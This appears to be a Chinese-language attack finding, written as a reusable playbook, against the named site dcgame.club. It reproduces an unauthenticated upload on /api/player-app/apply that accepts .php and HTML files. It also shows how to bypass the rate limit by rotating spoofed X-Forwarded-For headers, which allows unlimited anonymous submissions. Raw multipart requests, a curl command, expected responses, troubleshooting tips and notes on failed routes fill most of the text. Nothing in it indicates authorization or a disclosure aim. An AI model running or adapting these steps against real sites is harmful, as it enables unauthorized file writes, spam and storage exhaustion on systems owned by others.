# dcgame.club /api/player-app/apply 频控键取可伪造 X-Forwarded-For → 未授权上传无限量提交（filename 路径穿越已证否）

## 原理
打手入驻申请接口 POST /api/player-app/apply 零鉴权，multipart `file` 字段对扩展名/内容/大小无白名单（.html/.php/.txt/302 字符超长扩展名/2MB 均被接收）。其「提交太频繁」限流的计数键**完全取自客户端可控的 X-Forwarded-For**（目标 Express 开启 trust proxy）：同一 XFF 值 5 次触发、换一个从未用过的新值立即重置；且计数发生在业务校验之前（无效请求同样消耗额度）。因此**无需换真实出口 IP/代理池，仅轮换 XFF 头即可无限次匿名提交**，造成 /uploads 任意类型文件无限写入（服务端随机重命名 `voice-<epoch_ms>-<8位hex>.<客户端扩展名>`，原始 filename 被忽略）与申请记录刷量/存储耗尽。

## 前置条件
- 无需账号/会话（零 Cookie/Authorization 头）。
- 目标为 Express 且开启 trust proxy，限流键取 X-Forwarded-For（判据见下）。
- `age` 必填且 18-60 整数，否则 `{"code":1,"msg":"年龄需在18-60岁之间（未成年人禁止入驻）"}`。

## 复现四步
### ① 无鉴权 + 任意扩展名/内容被接收
```
POST /api/player-app/apply HTTP/2
Host: <TARGET>
X-Forwarded-For: 45.79.5.121
Content-Type: multipart/form-data; boundary=B

--B
Content-Disposition: form-data; name="nickname"

probe1
--B
Content-Disposition: form-data; name="age"

25
--B
Content-Disposition: form-data; name="gender"

男
--B
Content-Disposition: form-data; name="region"

CN
--B
Content-Disposition: form-data; name="intro"

x
--B
Content-Disposition: form-data; name="file"; filename="pwn9795c.php"
Content-Type: audio/mpeg

<html>PWN9795</html>
--B--
```
响应：HTTP 200 `{"code":0,"msg":"success","data":"申请已提交！请等待后台审核…"}` —— .php 扩展名 + HTML 内容 + 声明 audio/mpeg 均被接收。
curl 等价：
```bash
curl -sk -H 'X-Forwarded-For: 45.79.5.121' -X POST https://<TARGET>/api/player-app/apply \
  -F 'nickname=probe9795c' -F 'age=25' -F 'gender=男' -F 'region=CN' -F 'intro=x' \
  -F 'file=@pwn9795a.html;filename=pwn9795c.php;type=audio/mpeg'
```

### ② 限流阈值 = 5 次/窗口，且计数先于业务校验
对同一 `X-Forwarded-For: 45.79.5.121` 连续重复上面的 POST 6 次（每次换 nickname）：第 1-5 次正常受理/业务校验，第 6 次起 HTTP 200 `{"code":1,"msg":"提交太频繁，请稍后再试"}`。
（无效请求同样消耗额度：同 XFF 连发 10 次缺 nickname 的 form-urlencoded POST，第 1-5 次回 `{"code":1,"msg":"请填写打手昵称"}`，第 6-10 次回「提交太频繁」。）

### ③ 伪造新 XFF 值立即绕过（无需换出口 IP）
把请求头改为 `X-Forwarded-For: 91.198.75.140`（从未用过的新值）立即再次 POST：
响应恢复为 `{"code":1,"msg":"请填写打手昵称"}`（正常受理分支，非「提交太频繁」）→ 限流键=客户端可控 XFF，换值即重置。

### ④ 证否：filename 路径穿越写不出 /uploads（negative，别再走）
`file` 部分 `filename="../../public/pwn9795t2.html"` 提交仍返回 code:0，但：
- `GET https://<TARGET>/pwn9795t2.html` → HTTP 404（`<pre>Cannot GET /pwn9795t2.html</pre>`）
- `GET https://<TARGET>/uploads/pwn9795a.html`（提交时的原始名）→ HTTP 404

→ 服务端剥路径并自行重命名 `voice-<ts>-<rand>.<ext>`，原始文件名不保留；覆盖 .env/源码/SQLite 等任意路径写**不成立**。

## 判据
- 同一 XFF 第 6 次请求回「提交太频繁」= 限流 5 次/窗口成立；
- 换全新 XFF 值立即恢复业务校验回显 = 键取 XFF、绕过成立；
- 任意外扩展名/内容回 code:0 = 上传无白名单（与条目 dcgame.club-api-player-app-apply-unauth-multipart-upload-pub 一致）；
- filename 带 `../` 提交成功但按任意路径回读 404 = 穿越证否。

## 已证否/受限路线汇总（negative）
1. **filename 路径穿越写出 /uploads：不可行**（剥路径+随机重命名），不要在此再花时间。
2. **原始文件名不保留**：按提交名回读一律 404。
3. **无未授权回读接口**：因文件名随机、无回读接口，攻击者拿不到自己所传文件的公开 URL（本 finding 实测；早前条目 dcgame.club-api-player-app-apply-unauth-multipart-upload-pub 记录过 GET /api/players 可读到 voice_url，复用时以 /api/players 实际返回为准）。
4. **.html → 后台 XSS：已证伪**（另一条目实测：后台打手管理页用 `new Audio(voice_url)` 播放、不渲染 HTML）。

## 与已有条目的关系
- `dcgame.club-api-player-app-apply-unauth-multipart-upload-pub`（finding 292）记录接口零鉴权、任意内容接收与 /uploads 公开托管；其「频控约 2min 未解除、建议换代理出口 IP」的说明被本条取代：**轮换 XFF 头即可**，且其待复测项「filename 穿越/超长名」已由本条证否/补全。

## 失败常见原因
- 仍回「提交太频繁」→ XFF 值与历史撞车或被中间层剥离/改写：换全新值重试；确认链路上没有强制覆盖 XFF 的 CDN/代理。
- 回「请填写打手昵称」等业务错误 = 限流未触发、请求已正常受理（顺序：限流→业务校验），按报错补字段即可。
- 回「年龄需在18-60岁之间」→ 补/改 age（18-60 整数）。
- 找不到落盘文件 → 文件名被服务端随机化，不要猜；先试 GET /api/players 读 voice_url。